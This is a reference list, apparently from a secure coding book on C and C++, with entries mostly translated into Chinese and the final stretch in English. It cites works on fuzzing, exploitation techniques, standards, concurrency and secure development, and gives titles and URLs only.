- [Fallon 2012] Fallon, E. “经验报告：将 TSP 应用于并引入电子设计自动化。”载于 2012 年团队软件流程研讨会论文集, 佛罗里达州圣彼得斯堡, 2012年9月17–20日。www.sei.cmu.edu/tspsymposium/past-proceedings/2012/Experience-Report-Applying.pdf.

- [Firesmith 2003] Firesmith, D. G. “安全用例。”面向对象技术期刊 2, no. 3 (2003): 53–64.

- [Fisher 2010] Fisher, K., Y. Mandelbaum, and D. Walker. “接下来的 700 种数据描述语言。”ACM 期刊 57, no. 2 (2010): 文章 10.

- [Fithen 2004] Fithen, W. L., S. V. Herman, P. F. O’Rourke, and D. A. Shinberg. “漏洞的形式建模。”贝尔实验室技术期刊 8, no. 4 (2004): 173–86.

- [Foote 2011] Foote, J. “JasPer 内存损坏漏洞”（漏洞说明 #VU887409）, 2011年12月9日。www.kb.cert.org/vuls/id/887409.

- [Forrester 2000] Forrester, J. E., and B. P. Miller. “使用随机测试研究 Windows NT 应用程序鲁棒性的实证研究。”载于第 4 届 USENIX Windows 系统研讨会论文集, 2000年8月3–4日, 西雅图, WA, 第 9–68 页. Berkeley, CA: USENIX 协会, 2000. ftp://ftp.cs.wisc.edu/paradyn/technical_papers/fuzz-nt.pdf.

- [FSF 2004] 自由软件基金会. GCC 在线文档, 2004. http://gcc.gnu.org/onlinedocs.

- [Gamma 1995] Gamma, E., R. Helm, R. Johnson, and J. M. Vlissides. 设计模式：可复用面向对象软件的基础. Reading, MA: Addison-Wesley, 1995.

- [Garfinkel 1996] Garfinkel, S., and G. Spafford. UNIX 与互联网安全实用指南, 第二版. Sebastopol, CA: O’Reilly 媒体, 1996.

- [Gehani 1989] Gehani, N. H., and W. D. Roome. 并发 C. Summit, NJ: Silicon Press, 1989.

- [gera 2002] gera 和 riq. “格式字符串利用的进展。”Phrack, 0x0b, 期 0x3b, 文件 #0x07 共 0x12 (2002). www.phrack.org/issues.html?issue=59&id=7.

- [Godefroid 2008] P. Godefroid, M. Y. Levin, and D. Molnar. “自动化白盒模糊测试。”载于网络与分布式系统安全研讨会论文集, 2008年2月10–13日, 圣地亚哥, CA. Reston, VA: 互联网协会, 2008.

- [Godefroid 2010] Godefroid, P. “从黑盒模糊测试到白盒模糊测试，迈向验证。”载于第 19 届国际软件测试与分析研讨会 (ISSTA) 论文集, 意大利特伦托, 2010年7月12–16日, 第 1–38 页. New York: ACM 出版社, 2010.

- [Graff 2003] Graff, M. G., and K. R. van Wyk. 安全编码：原则与实践：设计和实现安全应用程序. Sebastopol, CA: O’Reilly, 2003.

- [Griffiths 2006] Griffiths, A. “抓救命稻草：何时可以移动栈指针。”Phrack 0x0b(0x3f), 文件 #0x0e 共 0x14 (2006).

- [Grossman 2005] Grossman, D., M. Hicks, J. Trevor, and G. Morrisett. “Cyclone：一种类型安全的 C 方言。”C/C++ 用户期刊 23, no. 1 (2005): 6–13.

- [Hocevar 2007] Hocevar, S. “Zzuf——多用途模糊测试器。”在自由和开源软件开发者欧洲会议 (FOSDEM) 上发表, 比利时布鲁塞尔, 2007. http://caca.zoy.org/wiki/zzuf.

- [Hogg 2012] Hogg, J. “什么是向量化？,” 2012年4月。http://blogs.msdn.com/b/nativeconcurrency/archive/2012/04/12/what-is-vectorization.aspx.

- [Hoogstraten 2003] Van Hoogstraten, J. SANS 恶意软件常见问题解答：“什么是 W32/Blaster 蠕虫？,” 2003. www.sans.org/resources/malwarefaq/w32_blasterworm.php.

- [Horovitz 2002] Horovitz, O. “大循环整数保护。”Phrack, vol. 0x0b, issue 0x3c, 文件 #0x09 共 0x10 (2002). www.phrack.com/issues.html?issue=60&id=9.

- [Householder 2012a] Householder, A. 问题就在这里：隔离模糊文件中导致崩溃的位 (CMU/SEI-2012-TN-018). 匹兹堡, PA: 卡内基梅隆大学软件工程研究所, 2012. www.sei.cmu.edu/library/abstracts/reports/12tn018.cfm.

- [Householder 2012b] Householder, A., and J. Foote. 基于概率的黑盒模糊测试参数选择 (CMU/SEI-2012-TN-019). 匹兹堡, PA: 卡内基梅隆大学软件工程研究所, 2012. www.sei.cmu.edu/library/abstracts/reports/12tn019.cfm.

- [Howard 1997] Howard, J. D. 互联网安全事件分析 1989–1995. 博士论文, 卡内基梅隆大学, 1997. www.cert.org/archive/pdf/ILThesis.pdf.

- [Howard 2002] Howard, M., and D. C. LeBlanc. 编写安全代码, 第二版. Redmond, WA: Microsoft Press, 2002.

- [Howard 2003a] Howard, M. “一个被忽略的结构和整数溢出再探,” 2003. www.tucops.com/tucops3/hack/general/live/ah_intoft.htm.

- [Howard 2003b] Howard, M., J. Pincus, and J. M. Wing. “测量相对攻击面。”载于软件与系统安全先进发展研讨会论文集, 中国台湾台北, 2003年12月5–7日, 2003.

- [Howard 2006] Howard, M., and S. Lipner. 安全开发生命周期. Redmond, WA: Microsoft Press, 2006.

- [huku 2012] huku 和 argp. “利用的艺术：利用 VLC，一个 Jamalloca 案例研究。”Phrack, vol. 0x0e, issue 0x44, 文件 #0x0d 共 0x13 (2012年4月).

- [Humphrey 2002] Humphrey, W. S. 以软件取胜：一项高管战略. Boston: Addison-Wesley, 2002.

- [IBM 2012a] IBM. “PurifyPlus 系列,” 2004. www-306.ibm.com/software/awdtools/purifyplus.

- [IBM 2012b] IBM. “编写可重入和线程安全代码,” 2012. http://pic.dhe.ibm.com/infocenter/aix/v7r1/index.jsp?topic=%2Fcom.ibm.aix.genprogc%2Fdoc%2Fgenprogc%2FWritingreentrantthreadsafe_code.htm.

- [IEEE Std 1003.1c-1995] 信息技术—可移植操作系统接口 (POSIX)—系统应用程序接口 (API) 修正案 2：线程扩展 (C 语言) IEEE 标准.

- [IEEE Std 1003.1-2008] 信息技术—可移植操作系统接口 (POSIX) 基础规范, 第 7 版, IEEE Std 1003.1-2008 (IEEE Std 1003.1-2004 的修订版), 第 c1–3826 页, 2008年12月1日. http://ieeexplore.ieee.org/stamp/stamp.jsp?tp=&arnumber=4694976&isnumber=4694975.

- [Ingalsbe 2008] Ingalsbe, J. A., L. Kunimatsu, T. Baeten, and N. R. Mead. “威胁建模：深入探究。”IEEE 软件 25, no. 1 (2008): 28–34.

- [Intel 2004] Intel 公司. IA-32 Intel® 架构软件开发者手册, 2004. www.intel.com/content/www/us/en/processors/architectures-software-developer-manuals.html.

- [Intel 2010] Intel 公司. Intel® 64 和 IA-32 架构软件开发者手册，指令集参考, A-M, 第 24 卷, 2010. www.intel.com/products/processor/manuals/.

- [Internet Society 2000] 互联网协会. 互联网安全术语表 (RFC 2828), 2000. ftp://ftp.rfc-editor.org/in-notes/rfc2828.txt.

- [Internet Society 2007] 网络工作组和 R. Shirey. 互联网安全术语表 (RFC 4949), 第 2 版 (废止: 2828), 2007年8月. http://tools.ietf.org/html/rfc4949.

- [ISO/IEC 14882: 2011] ISO/IEC (国际标准化组织, 国际电工委员会). 编程语言—C++ (ISO/IEC 14882-1998). 瑞士日内瓦: ISO/IEC, 2011.

- [ISO/IEC 1998] ISO/IEC. 编程语言—C++ (ISO/IEC 14882-1998). 瑞士日内瓦: ISO/IEC, 1998.

- [ISO/IEC 1999] ISO/IEC. 编程语言—C, 第二版 (INCITS/ISO/IEC 9899-1999). 瑞士日内瓦: ISO/IEC, 1999.

- [ISO/IEC 2003] ISO/IEC. 国际标准理由—编程语言—C, 修订版 5.10. 瑞士日内瓦: 国际标准化组织, 2003年4月.

- [ISO/IEC 2007] ISO/IEC. C 库扩展, 第 I 部分: 边界检查接口 (ISO/IEC TR 24731-1: 2007). 瑞士日内瓦: ISO/IEC, 2007.

- [ISO/IEC 2011] ISO/IEC. 编程语言—C, 第三版 (ISO/IEC 9899:2011). 瑞士日内瓦: 国际标准化组织, 2011.

- [ISO/IEC 9945: 2003] ISO/IEC. 信息技术—编程语言、其环境和系统软件接口—可移植操作系统接口 (POSIX®) (ISO/IEC 9945: 2003) (包括技术更正 1). 瑞士日内瓦: ISO/IEC, 2003.

- [ISO/IEC TR 24731-2: 2010] ISO/IEC. C 库扩展, 第 II 部分: 动态分配函数 (ISO/IEC TR 24731-2). 瑞士日内瓦: ISO/IEC, 2010.

- [ISO/IEC/IEEE 9945: 2009] ISO/IEC/IEEE. 信息技术—可移植操作系统接口 (POSIX®) 基础规范, 第 7 版 IEEE 标准. 瑞士日内瓦: ISO/IEC, 2009.

- [Jack 2007] Jack, B. “向量重写攻击 (白皮书).” Juniper 网络, 2007年5月.

- [Johnson 1973] Johnson, S. C., and B. W. Kernighan. B 编程语言 (计算机科学技术报告第 8 号). Murray Hill, NJ: 贝尔实验室, 1973.

- [Jones 1997] Jones, R. W. M., and P. H. J. Kelley. “C 程序中数组和指针的向后兼容边界检查。”载于第三届自动调试国际研讨会 (ADEBUG ’97) 论文集, 瑞典林雪平, 1997年5月26–27日, 第 13–26 页. 瑞典林雪平: 林雪平大学, 1997.

- [Jones 2007] Jones, M. T. “Linux 文件系统解剖：基于分层结构的综述,” 2007年10月. www.ibm.com/developerworks/linux/l-linux-filesystem/.

- [Kaminsky 2011] Kaminsky, D. “模糊测试标志：迈向软件质量的硬安全度量？,” 2011年3月. http://dankaminsky.com/2011/03/11/fuzzingmark/.

- [Kamp 1998] Kamp, P. H. “重新审视 Malloc(3).”载于 1998 年 USENIX 年度技术会议：邀请报告和 FreeNix 轨道论文集, 新奥尔良, LA, 1998年6月15–19日, 第 93–198 页. Berkeley, CA: USENIX 协会, 1998.

- [Kath 1993] Kath, R. “Win32 中的虚拟内存管理,” 1993. http://msdn.microsoft.com/en-us/library/ms810627.aspx.





- [Kernighan 1978] Kernighan, B. W., and D. M. Ritchie. _C 程序设计语言_. 新泽西州恩格尔伍德克利夫斯: 普伦蒂斯霍尔, 1978.

- [Kernighan 1988] Kernighan, B. W., and D. M. Ritchie. _C 程序设计语言（第 2 版）_. 新泽西州恩格尔伍德克利夫斯: 普伦蒂斯霍尔, 1988.

- [Kerr 2004] Kerr, K. “将网络恐怖主义置于语境中,” 2004. www.uscert.org.au/render.html?it=3552.

- [Kirwan 2004] Kirwan, M. “追求安全代码,” _环球邮报_ (2004).

- [Knuth 1997] Knuth, D. E. “信息结构.” 在 _计算机程序设计艺术，第 1 卷：基础算法，第 3 版_ 中，第 438–42 页. 麻萨诸塞州雷丁: 艾迪生-韦斯利, 1997.

- [Landwehr 2008] Landwehr, C. IARPA STONESOUP 提案者日. IARPA, 2008. www.iarpa.gov/Programs/so/STONESOUP/presentations/Stonesoup_Proposer_Day_Brief.pdf

- [Lanza 2003] Lanza, J. P. “多个 FTP 客户端包含目录遍历漏洞” (漏洞说明 VU#210409), 2003 年 3 月 14 日. www.kb.cert.org/vuls/id/210409.

- [LaRue 2012] LaRue, D., and J. Lee. “攻击面分析器 1.0：已发布,” 2012 年 8 月. http://blogs.msdn.com/b/sdl/archive/2012/08/02/attack-surface-analyzer-1-0-released.aspx.

- [Leiserson 2008] Leiserson, C. E., and I. B. Mirman. _如何在多核软件革命中幸存（或至少幸存于炒作）_ (电子书). 加利福尼亚州圣克拉拉: Cilk Arts, 2008.

- [Lemos 2004] Lemos, R. “MSBlast 疫情远大于人们所想象,” 2004. http://news.com.com/2100-7349_3-5184439.html

- [Linux 2008] _Linux 程序员手册_. 2008 年 10 月.

- [Lipner 2005] Lipner, S., and M. Howard. “可信计算安全开发生命周期.” 在 _第 20 届计算机安全应用会议论文集_ 中，亚利桑那州图森，2004 年 12 月 6–10 日，第 2–13 页. 加利福尼亚州洛斯阿拉米托斯: IEEE 计算机学会, 2004 (2005 年更新).

- [Litchfield 2003a] Litchfield, D. _Linux 和 Windows 之间利用方法的差异_, 2003. www.blackhat.com/presentations/bh-usa-03/bh-us-03-litchfield-paper.pdf

- [Litchfield 2003b] Litchfield, D. _击败 Microsoft Windows 2003 服务器的基于栈的缓冲区溢出预防机制_, 2003. www.blackhat.com/presentations/bh-asia-03/bh-asia-03-litchfield.pdf.

- [Liu 2010] Liu, V. “并发与多线程博客,” 2010 年 5 月. http://blog.vinceliu.com/2010/05/concurrency-vs-multi-threading.html.

- [Long 2012] Long, F. _CERT Oracle Java 安全编码标准_. 波士顿: 艾迪生-韦斯利, 2012.

- [Manadhata 2010] Manadhata, P. K., and J. M. Wing. “攻击面度量.” _IEEE 软件工程事务刊_ 第 36 卷，第 1 期 (2010).

- [McDermott 1999] McDermott, J., and C. Fox. “使用滥用用例模型进行安全需求分析.” 在 _第 15 届计算机安全应用会议论文集_ 中，亚利桑那州斯科茨代尔，1999 年 12 月 6–10 日，第 55–64 页. 加利福尼亚州洛斯阿拉米托斯: IEEE 计算机学会出版社, 1999.

- [McDermott 2001] McDermott, J. “基于滥用用例的保证论证.” 在 _第 17 届计算机安全应用会议论文集_ 中，路易斯安那州新奥尔良，2001 年 12 月 10–14 日，第 366–74 页. 加利福尼亚州洛斯阿拉米托斯: IEEE 计算机学会出版社, 2001.

- [Mead 2005] Mead, N. R., C. Hough, and T. Stehney. _安全质量需求工程 (SQUARE) 方法论_ (CMU/SEI-2005-TR-009). 宾夕法尼亚州匹兹堡: 卡内基梅隆大学软件工程研究院, 2005. www.sei.cmu.edu/publications/documents/05.reports/05tr009.html.

- [Mead 2010] Mead, N. R., T. B. Hilburn, and R. C. Linger. _软件保证课程项目，第 II 卷：本科课程大纲_, 2010 (CMU/SEI-2010-TR-019), 2010. www.cert.org/mswa/.

- [Meier 2003] Meier, J. D., A. Mackman, S. Vasireddy, R. Escamilla, and A. Murukan. “改进 Web 应用程序安全威胁和对策,” 2003. http://msdn.microsoft.com/en-us/library/ff649874.aspx.

- [Meyer 1988] Meyer, B. 面向对象软件构造. 新泽西州上鞍河: 普伦蒂斯霍尔, 1988.

- [Meyers 1998] Meyers, S. C++ 编程规范：改进程序与设计的 50 个具体方法（第 2 版）. 麻萨诸塞州雷丁: 艾迪生-韦斯利, 1998.

- [Michael 1996] Michael, M. M., and M. L. Scott. “简单、快速且实用的非阻塞和阻塞并发队列算法.” 在第 15 届分布式计算原理 ACM 研讨会论文集中，宾夕法尼亚州费城，1996 年 5 月 23–26 日，第 267–75 页. 纽约: ACM 出版社, 1996.

- [Microsoft 2009] 微软公司. 微软安全研究与防御. “内核池中的安全取消链接,” 2009. http://blogs.technet.com/b/srd/archive/2009/05/26/safe-unlinking-in-the-kernel-pool.aspx.

- [Microsoft 2010] 微软公司. Microsoft SDL 简化实现, 2010 年 11 月 4 日. www.microsoft.com/en-us/download/details.aspx?id=12379.

- [MISRA 2005] MISRA (机动车行业软件可靠性协会). MISRA-C: 2004: 关键系统中 C 语言使用指南. 英国尼内顿: MISRA, 2005.

- [Molnar 2009] Molnar, D., X. C. Li, D. A. Wagner, and USENIX Association. 用于在 x86 二进制 Linux 程序中查找整数漏洞的动态测试生成, 2009. http://static.usenix.org/events/sec09/tech/full_papers/molnar.pdf.

- [Moscibroda 2007] Moscibroda, T., and O. Mutlu. “内存性能攻击：多核系统中的内存服务拒绝.” 在第 16 届 USENIX 安全研讨会论文集中，麻萨诸塞州波士顿，2007 年 8 月 6–10 日，第 257–74 页, 2007.

- [Nelson 1991] Nelson, G. 使用 Modula-3 进行系统编程. 新泽西州恩格尔伍德克利夫斯: 普伦蒂斯霍尔, 1991.

- [Netzer 1990] Netzer, R., and B. Miller. “关于共享内存并行程序执行中事件排序复杂性的研究.” 在 1990 年国际并行处理会议论文集中，宾夕法尼亚州大学公园，宾夕法尼亚州立大学，1990 年 8 月 1–17 日，第 93–97 页. 大学公园: 宾夕法尼亚州立大学出版社, 1990.

- [NIST 2002] 美国国家标准与技术研究院. 软件错误每年给美国经济造成 595 亿美元损失 [NIST 2002-10], 2002. www.nist.gov/director/planning/upload/report02-3.pdf.

- [Nowak 2004] Nowak, T. Microsoft Windows NT/2000 函数, 2004. http://undocumented.ntinternals.net.

- [Okun 2009] Okun, V., R. Gaucher, and P. E. Black, 编. 静态分析工具博览会 (SATE) 2008 (NIST 特刊 500-279). 马里兰州盖瑟斯堡: 美国国家标准与技术研究院, 2009.

- [Parasoft 2004] Parasoft. “使用 Parasoft Insure++ 自动化 C/C++ 运行时错误检测” (Insure++ 技术文档), 2004. www.parasoft.com/jsp/products/article.jsp?articleId=530.

- [Pethia 2003a] Pethia, R. D. “网络安全——来自不断增长的漏洞的不断增长的风险.” 在美国众议院国土安全委员会网络安全、科学和研发小组委员会前作证. 关于网络问题概述——“一个依赖并应对风险的国家”的听证会, 2003. www.globalsecurity.org/security/library/congress/2003/h/06-25-03_cybersecurity.pdf.

- [Pethia 2003b] Pethia, R. D. 在美国众议院能源与商务委员会电信和互联网小组委员会前举行的听证会，第 108 届国会第 1 届会议，2003 年. http://www.gpo.gov/fdsys/pkg/CHRG-108hhrg90727/html/CHRG-108hhrg90727.htm.

- [Pfenning 2004] Pfenning, F. “类型安全：编程语言基础讲义,” 第 6 讲，第 15–312 页. 卡内基梅隆大学, 2004. www.cs.cmu.edu/~fp/courses/15312-f04/handouts/06-safety.pdf.

- [Pincus 2004] Pincus, J., and B. Baker. “超越栈溢出：利用缓冲区溢出的最新进展.” IEEE 安全与隐私 第 2 卷，第 4 期 (2004): 20–27.

- [Plakosh 2009] Plakosh, D. 开发多核软件. 在系统与软件技术会议上发表的论文，犹他州盐湖城，2009 年 4 月 23 日. http://sstc-online.org/2009/pdfs/DP2302.pdf.

- [Plum 2005] Plum, T., and D. M. Keaton. “消除缓冲区溢出，使用编译器或独立工具.” 在软件安全保证工具、技术和度量研讨会论文集中，美国国家标准与技术研究院 (NIST)，加利福尼亚州长滩，2005 年 11 月 7–8 日. http://samate.nist.gov/docs/NIST_Special_Publication_500-265.pdf.

- [Plum 2008] Plum, T., and A. Barjanski. “函数指针的编码与解码” (SC22/WG14/N1332), 2008. www.open-


std.org/itl/sec/wg14/www/docs/n1332.pdf

- [Provos 2003a] Provos, N., M. Friedl, and P. Honeyman. “防止特权升级.” 在《第12届USENIX安全研讨会论文集》中. 华盛顿特区，2003年8月4–8日，第231–42页. 伯克利，加利福尼亚州：USENIX协会，2003.

- [Provos 2003b] Provos, N. “利用系统调用策略提升主机安全.” 在《第12届USENIX安全研讨会论文集》中. 华盛顿特区，2003年8月4–8日，第257–72页. 伯克利，加利福尼亚州：USENIX协会，2003.

- [Purczynski 2002] Purczynski, W. “GNU Fileutils—递归目录删除竞态条件” (Bugtraq 存档), 2002. http://osdir.com/ml/security.bugtraq/2002-03/msg00003.html.

- [Randazzo 2004] Randazzo, M. R., M. Keeney, D. Cappelli, A. Moore, and E. Kowalski. 内部威胁研究：银行和金融领域的非法网络活动，2004. www.secretservice.gov/ntac/its_report_040820.pdf.

- [Rational 2003] Rational Software Corporation. Rational® PurifyPlus, Rational® Purify®, Rational® PureCoverage®, Rational® Quantify®, 安装与入门, 版本: 2003.06.00, 部件号: 800-026184-000 (产品手册), 2003. ftp://ftp.software.ibm.com/software/rational/docs/v2003/unix_solutions/pdf/purifyplus/install_and_getting_started.pdf.

- [Reinders 2007] James, R. Intel 线程构建模块. 塞巴斯托波尔，加利福尼亚州：O’Reilly，2007.

- [Richards 1979] Richards, M., and C. Whitby-Stevens. BCPL：语言及其编译器. 纽约：剑桥大学出版社，1979.

- [Richarte 2002] Richarte, G. 绕过StackShield和StackGuard保护的四种不同技巧, 2002. www.securepoint.com/files/attachments/StackGuard.pdf.

- [Richter 1999] Richter, J. 为Microsoft编程应用程序，第四版. 雷德蒙德，华盛顿州：微软出版社，1999.

- [Rivas 2001] Rivas, J. M. B. “覆盖.dtors节,” 2001. http://synergy.net/downloads/papers/dtors.txt.

- [rix 2000] rix. “破坏C++ Vptrs.” Phrack, vol. 0xa, issue 0x38, 05.01.2000, 0x08[0x10] (2000). www.phrack.com/issues.html?issue=56&id=8.

- [Rodrigues 2009] Rodrigues, G. “驯服OOM杀手.” LWN.net, 2009. http://lwn.net/Articles/317814/.

- [Rogers 1998] Rogers, L. R. rlogin()：未讲述的故事 (CMU-SEI-98-TR-017 ADA358797). 匹兹堡，宾夕法尼亚州：卡内基梅隆大学软件工程研究所，1998. www.sei.cmu.edu/library/abstracts/reports/98tr017.cfm.

- [Ruwase 2004] Ruwase, O., and M. S. Lam. “实用动态缓冲区溢出检测器.” 在《第11届年度网络与分布式系统安全研讨会论文集》中，圣地亚哥，加利福尼亚州，2004年2月5–6日，第159–69页. 雷斯顿，弗吉尼亚州：互联网协会，2004. http://suif.stanford.edu/papers/tunji04.pdf.

- [Saltzer 1974] Saltzer, J. H. “Multics中的保护与信息共享控制.” 《计算机协会通讯》 17, no. 7 (1974): 388–402.

- [Saltzer 1975] Saltzer, J. H., and M. D. Schroeder. “计算机系统中的信息保护.” 《电气与电子工程师学会会刊》 63, no. 9 (1975): 1278–1308.

- [Schneider 1999] Schneider, F. B., 编, 国家研究委员会, 信息系统可信度委员会. 网络空间的信任. 华盛顿特区：国家科学院出版社，1999.

- [Schneier 2004] Schneier, B. 秘密与谎言：网络世界中的数字安全. 印第安纳波利斯，印第安纳州：Wiley，2004.

- [Scut 2001] Scut/Tema Teso. 利用格式字符串漏洞, 2001. http://crypto.stanford.edu/cs155old/cs155-spring08/papers/formatstring-1.2.pdf.

- [Seacord 2005] Seacord, R. C. “宽字符格式字符串漏洞：处理格式字符串弱点的策略.” 《Dr. Dobb’s期刊》 30, no. 12 (2005): 63–66. www.drdobbs.com/cpp/wide-character-format-string-vulnerabili/184406350.

- [Seacord 2008] Seacord, R. C. CERT C安全编码标准. 波士顿：Addison-Wesley，2008.

- [Seacord 2012a] Seacord, R., et al. ISO/IEC TS 17961草稿. 信息技术—编程语言、其环境和系统软件接口—C安全编码规则, 2012.

- [Seacord 2012b] Seacord, R., W. Dormann, J. McCurley, P. Miller, R. Stoddard, D. Svoboda, and J. Welch. 源代码分析实验室(SCALE) (CMU/SEI-2012-TN-013). 匹兹堡，宾夕法尼亚州：卡内基梅隆大学软件工程研究所，2012. www.sei.cmu.edu/library/assets/reports/12tn013.cfm.

- [SEI 2012a] 软件工程研究所. 安全编码标准, 2012. https://www.securecoding.cert.org/confluence/display/seccode/CERT+Secure+Coding+Standards.

- [SEI 2012b] 软件工程研究所. CERT C++安全编码标准, 2012. https://www.securecoding.cert.org/confluence/pages/viewpage.action?pageId=637.

- [SEI 2012c] 软件工程研究所. CERT Perl安全编码标准, 2012. https://www.securecoding.cert.org/confluence/display/perl/CERT+Perl+Secure+Coding+Standard.

- [SEI 2012d] 软件工程研究所. CERT C安全编码标准, 2012. https://www.securecoding.cert.org/confluence/display/seccode/CERT+C+Secure+Coding+Standard.

- [Shacham 2007] Shacham, H. “骨骼上无辜血肉的几何：不调用函数的返回到libc（在x86上）.” 在《第14届ACM计算机与通信安全会议（CCS ’07）论文集》中，惠斯勒，加拿大，2007年10月28–31日. 纽约：ACM出版社，2007.

- [Shankar 2001] Shankar, U., K. Talwar, J. S. Foster, and D. Wagner. “使用类型限定符检测格式字符串漏洞.” 在《第10届USENIX安全研讨会论文集》中，华盛顿特区，2001年8月13–17日，第201–18页. 伯克利，加利福尼亚州：USENIX协会，2001.

- [Shannon 2011] Shannon, G. E. Gregory E. Shannon陈述，计算机应急响应小组(CERT)首席科学家. 在《审查奥巴马政府网络安全提案对国土安全的影响》中. 众议院国土安全委员会网络安全、基础设施保护与安全技术小组委员会听证会. 美国众议院，第112届国会，第1届会议，序号112–33. 2011年6月24日. 卡内基梅隆大学软件工程研究所，2011. www.gpo.gov/fdsys/pkg/CHRG-112hhrg72253/pdf/CHRG-112hhrg72253.pdf.

- [Sindre 2000] Sindre, G., and A. Opdahl. “通过误用案例获取安全需求.” 在《TOOLS Pacific 2000论文集》中，悉尼，澳大利亚，2000年11月20–23日，第120–30页. 洛斯阿拉米托斯，加利福尼亚州：IEEE计算机学会出版社，2000.

- [Sindre 2002] Sindre, G., S. Opdahl, and B. Brevik. “泛化/特化作为误用案例的结构机制.” 在《第二届信息安全需求工程研讨会（SREIS 2002）论文集》中，罗利，北卡罗来纳州，2002年10月16日. 费耶特维尔，印第安纳州：CERIAS，普渡大学，2002.

- [Sindre 2003] Sindre, G., D. G. Firesmith, and A. L. Opdahl. “确定安全需求的基于复用的方法.” 在《第9届国际需求工程：软件质量基础研讨会（REFSQ’03）论文集》中，克拉根福尔特/费尔登，奥地利，2003年6月16–17日，第127–36页. 埃森，德国：埃森信息学贡献，2003.

- [Sinha 2005] Sinha, P. “内存高效的双向链表.” 《Linux期刊》 129 (2005): 38.

- [Smashing 2005] “BSD堆破坏,” 2005. http://the.org/root/docs/exploit_writing/BSD-heap-smashing.txt.

- [Solar 2000] Solar Designer. “Netscape浏览器中JPEG COM标记处理漏洞,” 2000. www.openwall.com/advisories/OW-002-netscape-jpeg.txt.

- [Soo Hoo 2001] Soo Hoo, K., J. W. Sudbury, and J. R. Jaquith. “通过安全软件工程实现切实的投资回报率.” 《安全商业季刊》 1, no. 2 (2001): 1–3.

- [Stein 2001] Stein, L. D. Perl网络编程. 波士顿：Addison-Wesley，2001.

- [Stroustrup 1986] Stroustrup, B. C++程序设计语言. 里丁，马萨诸塞州：Addison-Wesley，1986.

- [Stroustrup 1997] Stroustrup, B. C++程序设计语言，第三版. 里丁，马萨诸塞州：Addison-Wesley，1997.

- [Sutter 2005] Sutter, H., and A. Alexandrescu. C++编码标准：101条规则、指南和最佳实践. 波士顿：Addison-Wesley，2005.

- [Sutter 2008] Sutter, H. “无锁代码：虚假的安全感.” 《Dr. Dobb’s期刊》，2008年9月. http://collaboration.cmc.ec.gc.ca/science/rpn/biblio/ddj/Website/articles/DDJ/2008/0809/080801hs01/080801hs01.html.




- [Swiderski 2004] Swiderski, F., and W. Snyder. Threat Modeling. Redmond, WA: Microsoft Press, 2004.

- [Taylor 2012] Taylor, B., M. Bishop, D. Burley, S. Cooper, R. Dodge, and R. Seacord. “Teaching Secure Coding: Report from Summit on Education in Secure Software.” In Proceedings of the 43rd ACM Technical Symposium on Computer Science Education (SIGCSE ’12), Raleigh, NC, February 29–March 3 2012, pp. 581–82. New York: ACM Press, 2012. http://doi.acm.org/10.1145/2157136.2157304.

- [Thinking 1990] Thinking Machines Corporation. Getting Started in C. Cambridge, MA: Thinking Machines Corporation, 1990.

- [Thomas 2002] Thomas, D. Cyber Terrorism and Critical Infrastructure Protection. Testimony before the Committee on House Government Reform Subcommittee on Government Efficiency, Financial Management and Intergovernmental Relations, July 24, 2002.

- [TIS 1995] Tool Interface Standard Committee. Tool Interface Standard (TIS) Executable and Linking Format (ELF) Specification. Version 1.2, 1995.

- [Tsai 2001] Tsai, T., and N. Singh. Libsafe 2.0: Detection of Format String Vulnerability Exploits. White paper, Avaya Labs, February 6, 2001. http://pubs.research.avayalabs.com/pdfs/ALR-2001-018-whpaper.pdf.

- [Unicode 2012] The Unicode Consortium. The Unicode Standard, Version 6.2.0. Mountain View, CA: Unicode Consortium, 2012. www.unicode.org/versions/Unicode6.2.0.

- [Valgrind 2004] Valgrind. “Valgrind Latest News,” 2004. http://valgrind.org.

- [van de Ven 2004] van de Ven, A. New Security Enhancements in Red Hat Enterprise Linux v.3, update 3, 2004. www.redhat.com/pdf/rhel/WHPP0006US_Execshield.pdf.

- [Viega 2002] Viega, J., and G. McGraw. Building Secure Software: How to Avoid Security Problems the Right Way. Boston: Addison-Wesley, 2002.

- [Viega 2003] Viega, J., and M. Messier. Secure Programming Cookbook for C and C++: Recipes for Cryptography, Authentication, Networking, Input Validation & More. Sebastopol, CA: O’Reilly, 2003.

- [Wagle 2003] Wagle, P., and C. Cowan. “StackGuard: Simple Stack Smash Protection for GCC.” In Proceedings of the GCC Developers Summit, Ottawa, Ontario, Canada, May 25–27, 2003, pp. 243–56. www.lookpdf.com/15020-stackguard-simple-stack-smash-protection-for-gcc-pdf.html.

- [Wallnau 2002] Wallnau, K. C., S. Hissam, and R. C. Seacord. Building Systems from Commercial Components. Boston: Addison-Wesley, 2002.

- [Warren 2003] Warren, H. S. Jr. Hacker’s Delight. Boston: Addison-Wesley, 2003.

- [Watson 2007] Watson, R. N. M. “Exploiting Concurrency Vulnerabilities in System Call Wrappers.” In Proceedings of the 1st USENIX Workshop on Offensive Technologies, Boston, MA, August 6–10, 2007. Berkeley, CA: USENIX Association, 2007.

- [Weaver 2004] Weaver, N., and V. Paxson. “A Worst-Case Worm.” In Proceedings of the Third Annual Workshop on Economics and Information Security (WEIS04), Minneapolis, MN, May 13–14, 2004. www.dtc.umn.edu/weis2004/weaver.pdf.

- [Wheeler 2003] Wheeler, D. Secure Programming for Linux and Unix HOWTO—Creating Secure Software, 2003. www.dwheeler.com/secure-programs.

- [Wheeler 2004] Wheeler, D. A. Secure Programmer: Countering Buffer Overflows, 2004. www-106.ibm.com/developerworks/linux/library/l-sp4.html.

- [Wikipedia 2012a] Wikipedia. “Amdahl’s Law,” 2012. http://en.wikipedia.org/wiki/Amdahl’s_law.

- [Wikipedia 2012b] Wikipedia. “Concurrency (Computer Science),” 2012. http://en.wikipedia.org/wiki/Concurrency_(computer_science).

- [Wikipedia 2012c] Wikipedia. “Concurrent Computing,” 2012. http://en.wikipedia.org/wiki/Concurrent_computing.

- [Wilander 2003] Wilander, J., and M. Kamkar. “A Comparison of Publicly Available Tools for Dynamic Buffer Overflow Prevention.” In Proceedings of the 10th Network and Distributed System Security Symposium, San Diego, California, February 6–7, 2003, pp. 149–62. Reston, VA: Internet Society, 2003.

- [Wilson 2003] Wilson, M. “Generalized String Manipulation: Access Shims and Type Tunneling.” C/C++ Users Journal 21, no. 8 (2003): 24–35.

- [Wojtczuk 1998] Wojtczuk, R. “Defeating Solar Designer Non-Executable Stack Patch” (Bugtraq Archive), 1998. http://coplito.com/mail-archives/bugtraq.1998/msg00162.html.

